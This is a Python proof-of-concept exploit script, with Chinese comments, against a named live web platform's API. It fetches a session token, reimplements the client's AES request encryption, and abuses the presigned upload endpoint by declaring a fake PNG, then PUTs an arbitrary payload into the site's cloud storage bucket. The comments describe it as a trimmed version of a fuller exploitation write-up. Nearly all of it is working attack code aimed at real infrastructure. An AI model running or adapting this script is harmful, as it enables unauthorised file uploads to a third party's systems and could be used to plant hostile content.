#!/usr/bin/env python3
# 精简脚本版。完整版（失败对照表 + 利用边界实测矩阵）见知识库 id=498。
# 依赖：pip install pycryptodome；环境变量 ARTEX_UA、BUCKET
import base64, hashlib, json, os, subprocess, sys, time, uuid
from Crypto.Cipher import AES

HOST = os.environ.get("H", "k8h5g64gf74.nexinfrax.com")
SITE = os.environ.get("SITE", "2778")
UA = os.environ.get("ARTEX_UA", "Mozilla/5.0")
IV = b"5421698523412578"


def curl(args):
    r = subprocess.run(["curl", "-sk", "--noproxy", "*", "-m", "20", "-A", UA] + args,
                       capture_output=True, text=True)
    return r.stdout


def token():
    out = curl(["-H", "x-data-mode: plain", "-H", "siteCode: " + SITE, "-H", "currency: CNY",
                "-H", "domain: " + HOST,
                "https://%s/hall/api/gohal/getSysInfo?now=%d&os_type=1" % (HOST, int(time.time()))])
    return json.loads(out)["data"]["token"]


def _k(tok):
    t = tok.encode()
    return hashlib.md5(t + hashlib.md5(t).hexdigest().encode()).hexdigest()[2:18].encode()


def enc(tok, obj):
    pt = json.dumps(obj, separators=(",", ":")).encode()
    if len(pt) % 16:
        pt += b"\0" * (16 - len(pt) % 16)
    return base64.b64encode(AES.new(_k(tok), AES.MODE_CBC, IV).encrypt(pt)).decode()


def dec(tok, b):
    pt = AES.new(_k(tok), AES.MODE_CBC, IV).decrypt(base64.b64decode(b))
    p = pt[-1]
    return (pt[:-p] if 0 < p <= 16 else pt.rstrip(b"\0")).decode()


def main(body=b"PROOF"):
    tok = token()
    hb = base64.b64encode(hashlib.md5(body).digest()).decode()
    payload = {"deviceFingerprint": "abc",
               "fileInfos": [{"fileName": "p.png", "fileType": "image/png",
                              "fileMD5": hb, "fileSize": len(body)}]}
    out = curl(["-H", "x-data-mode: chipher", "-H", "siteCode: " + SITE, "-H", "currency: CNY",
                "-H", "domain: " + HOST, "-H", "token: " + tok, "-H", "content-type: text/plain",
                "-X", "POST", "--data-binary", enc(tok, payload),
                "https://%s/hall/api/finance/upload/presigned/urls" % HOST])
    # 限流时明文 JSON 在前、密文在后
    cipher = out[out.rfind("}") + 1:] if "}" in out else out
    j = json.loads(dec(tok, cipher))["data"][0]
    bucket = os.environ["BUCKET"]  # e.g. 78egj9-2778-ppp
    url = "https://%s.oss-cn-hongkong.aliyuncs.com%s" % (bucket, j["path"])
    hs = []
    for k, v in j["headers"].items():
        if k != "Content-Length":
            hs += ["-H", "%s: %s" % (k, v)]
    open("payload.bin", "wb").write(body)
    print("PUT:", curl(hs + ["-X", "PUT", "--data-binary", "@payload.bin",
                             "-o", "/dev/null", "-w", "%{http_code}", "-D", "put.hdr", url]))
    print(open("put.hdr").read())


if __name__ == "__main__":
    main()